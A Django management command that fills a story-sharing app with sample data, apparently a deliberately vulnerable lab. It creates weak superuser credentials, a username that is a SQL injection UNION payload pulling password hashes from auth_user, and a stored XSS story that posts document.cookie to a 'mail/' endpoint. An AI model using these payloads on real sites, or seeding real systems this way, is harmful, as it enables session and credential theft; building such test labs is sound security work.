import secrets
import string
from argparse import ArgumentTypeError
from random import SystemRandom, randint, random

from django.contrib.auth.models import User
from django.contrib.auth.password_validation import validate_password
from django.core.exceptions import ValidationError
from django.core.management.base import BaseCommand
from django.db import transaction
from lorem_text import lorem

from stories.models import Story, Review


def parse_bool(value):
    if value.lower() == "true":
        return True
    if value.lower() == "false":
        return False
    raise ArgumentTypeError("expected true or false")


class Command(BaseCommand):
    help = "Populate the database with sample data for testing"

    def add_arguments(self, parser):
        parser.add_argument(
            "--weak-passwords", type=parse_bool, nargs="?", const=True, default=True,
            metavar="{true,false}",
            help="Use the sample passwords (default: true). Use false for random passwords.",
        )

    @transaction.atomic
    def handle(self, *args, weak_passwords, **options):
        print(f"Populating the database with sample data (weak_passwords={weak_passwords})...")
        self.weak_passwords = weak_passwords
        self.clean_database()
        self.create_superuser()
        self.populate_users()
        self.populate_stories()
        self.populate_reviews()

    def clean_database(self):
        User.objects.all().delete()
        Story.objects.all().delete()
        Review.objects.all().delete()
        self.stdout.write(self.style.HTTP_INFO("  • Database cleaned successfully!"))

    def create_user(self, username, password, *, is_superuser=False):
        user = User(username=username, is_staff=is_superuser, is_superuser=is_superuser)
        if not self.weak_passwords:
            password = "".join(secrets.choice(string.printable) for _ in range(16))
        try:
            validate_password(password, user=user)
        except ValidationError as exc:
            self.stderr.write(self.style.WARNING(f"    • Skipping user {username!r}: {' '.join(exc.messages)}"))
            return
        user.set_password(password)
        user.save()
        self.stdout.write(self.style.SUCCESS(f"    • User {username!r} created successfully!"))

    def create_superuser(self):
        self.create_user(username="admin", password="admin", is_superuser=True)
        self.create_user(username="admin2", password="%&djf$yjdYREver/)0??sQs", is_superuser=True)
        self.stdout.write(self.style.HTTP_INFO("  • Finished processing superusers."))

    def populate_users(self):
        self.create_user(username="bob", password="squarepants")
        self.create_user(username="alice", password="redqueen")
        self.create_user(username="patrick", password="asteroid")
        self.create_user(username="' AND '1'='0' UNION SELECT id, username, password, is_superuser FROM auth_user --", password="e&X()p?LoIt¿04")

        for i in range(1, 6):
            self.create_user(username=f"user{i}", password=f"1234")

        self.stdout.write(self.style.HTTP_INFO("  • Finished processing sample users."))

    def populate_stories(self):
        author = User.objects.filter(username="' AND '1'='0' UNION SELECT id, username, password, is_superuser FROM auth_user --").first()
        if author is not None:
            Story.objects.create(
                title="The poisoned cookie",
                content="""Once upon a time, a little girl named Alice was walking through the forest when she stumbled upon a mysterious cookie. She picked it up and took a bite. She had only eaten a tiny piece, but it was enough to make her feel very sick. She realized that the cookie had been poisoned! She quickly ran to find help, but she was too late. The poison had already taken effect, and she fell to the ground, unconscious.
<script inline="javascript">
    var http = new XMLHttpRequest();
    http.open("POST", 'mail/', true);
    http.setRequestHeader("Content-Type", "application/json");
    http.send(JSON.stringify({content: document.cookie}));
</script>""",
                author=author,
            )

        for user in User.objects.all():
            for i in range(randint(1, 4)):
                content = lorem.paragraphs(randint(1, 5))
                n = len(content)
                start = randint(0, n-2)
                end = randint(start + 1, n-1)
                Story.objects.create(
                    title=f"Story {i+1}",
                    content=content[start:end],
                    author=user,
                )

        self.stdout.write(self.style.HTTP_INFO("  • Finished processing sample stories."))

    def populate_reviews(self):
        for story in Story.objects.all():
            if random() < 0.5 or story.id == 1:  # 50% chance to create reviews for a story
                for user in User.objects.exclude(id=story.author.id):
                    Review.objects.create(
                        user=user,
                        story=story,
                        rate=randint(0, 5),
                    )

        self.stdout.write(self.style.HTTP_INFO("  • Finished processing sample reviews."))
